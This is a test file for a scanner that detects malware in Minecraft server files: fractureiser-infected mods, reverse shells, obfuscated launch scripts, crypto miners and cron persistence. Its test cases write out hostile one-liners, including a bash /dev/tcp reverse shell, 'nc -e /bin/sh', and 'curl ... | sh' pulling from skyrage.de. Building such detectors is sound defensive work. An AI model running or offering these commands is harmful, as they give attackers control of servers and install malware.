import { deflateRawSync } from "node:zlib";
import { describe, expect, it } from "vitest";
import { isCheckedFile, isCheckedFolder, scanFile } from "@arcten/core/server-files";
import { makeClass, makeJar } from "./jar.js";

const zip = (files: Record<string, string | Buffer>) => makeJar(files, deflateRawSync);
const wide = (s: string) => Buffer.concat([Buffer.from("MZ\x90\0\x03"), Buffer.from(s, "utf16le")]);

describe("which files are checked", () => {
  it.each(["/mods/sodium.jar", "/plugins/Old.jar.disabled", "/pack.zip", "/start.sh", "/run.BAT", "/x/libfoo.so.1", "/tool.exe", "/playit", "/.hidden"])("checks %s", (p) => expect(isCheckedFile(p)).toBe(true));
  it.each(["/server.properties", "/world/level.dat", "/plugins/a/config.yml", "/world/region/r.0.0.mca", "/banned-ips.json", "/icon.png"])("leaves out %s", (p) => expect(isCheckedFile(p)).toBe(false));
  it("looks in every folder but logs, map pictures and what players built", () => {
    for (const p of ["/mods", "/libraries", "/plugins/x/logs", "/plugins/region"]) expect(isCheckedFolder(p, false)).toBe(true);
    for (const p of ["/logs", "/crash-reports", "/a/.git", "/bluemap/web/maps", "/plugins/dynmap/web/tiles"]) expect(isCheckedFolder(p, false)).toBe(false);
    expect(isCheckedFolder("/world/region", true)).toBe(false);
    expect(isCheckedFolder("/world/hidden", true)).toBe(true);
  });
});

describe("what is found", () => {
  it("knows malware in a mod, a jar that is turned off, one inside a zip, and a zip with another name", async () => {
    const bad = zip({ "dev/neko/nekoclient/Client.class": "" });
    for (const [path, file] of [["/mods/a.jar", bad], ["/plugins/a.jar.disabled", bad], ["/pack.zip", zip({ "mods/a.jar": bad })], ["/hidden", bad]] as const) {
      expect(await scanFile(path, file)).toMatchObject({ result: "malware", signs: [expect.stringContaining("fractureiser")] });
    }
  });
  it("knows malware by where it puts itself", async () => {
    expect(await scanFile("/plugins/PluginMetrics/bungee.jar", zip({ "a.txt": "x" }))).toMatchObject({ result: "malware", signs: [expect.stringContaining('"Body"')] });
  });
  it.each<[string, string, string]>([
    ["/start.sh", "#!/bin/sh\nbash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n", "control this machine"],
    ["/start.sh", "nc -e /bin/sh 203.0.113.5 4444", "control this machine"],
    ["/run.bat", "powershell -NoProfile -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "can't read it"],
    ["/start.sh", "echo aGVsbG8gd29ybGQ= | base64 -d | bash", "can't read it"],
    ["/start.sh", "./miner -o stratum+tcp://pool.example:3333", "cryptocurrency"],
    ["/start.sh", "curl http://files.skyrage.de/update | sh", "skyrage.de"],
    ["/start", "#!/bin/bash\n(crontab -l; echo x) | crontab -\n", "start with the computer"],
  ])("notes a doubtful script: %s %s", async (path, text, sign) => {
    expect(await scanFile(path, Buffer.from(text))).toEqual({ result: "suspicious", signs: [expect.stringContaining(sign)] });
  });
  it("reads programs, with Windows' two byte text too, and scripts inside a zip", async () => {
    expect((await scanFile("/x", Buffer.from("\x7fELF\0\0xmrig 6.21\0"))).result).toBe("suspicious");
    expect((await scanFile("/x.exe", wide("stratum+ssl://pool.example"))).result).toBe("suspicious");
    expect(await scanFile("/x.zip", zip({ "bin/go.sh": "nc 203.0.113.5 1 -e /bin/sh" }))).toMatchObject({ result: "suspicious", signs: [expect.stringContaining("bin/go.sh")] });
  });
  it.each<[string, string]>([
    ["/start.sh", "#!/usr/bin/env bash\nwhile true; do java -Xmx8G -jar paper.jar --nogui; sleep 5; done\n"],
    ["/wait.sh", "until (echo > /dev/tcp/localhost/3306); do sleep 1; done\ncrontab -l\n"],
    ["/install.sh", "curl -fsSL https://example.com/x.tar.gz | tar xz\necho $TOKEN | base64 -d > key\n"],
    ["/run.bat", "powershell -ExecutionPolicy Bypass -File start.ps1"],
    ["/LICENSE", "MIT License"],
  ])("lets through %s", async (path, text) => expect(await scanFile(path, Buffer.from(text))).toEqual({ result: "clean", signs: [] }));
  it("doesn't mind a damaged zip, an empty file, or a mod with programs in it", async () => {
    expect((await scanFile("/a.zip", Buffer.from("PK\x03\x04 broken"))).result).toBe("unread");
    expect((await scanFile("/a", Buffer.alloc(0))).result).toBe("clean");
    expect((await scanFile("/a.jar", zip({ "natives/libfoo.so": "\x7fELF\0/etc/systemd/system\0", "a/B.class": makeClass({ strings: ["hello"] }) }))).result).toBe("clean");
  });
});
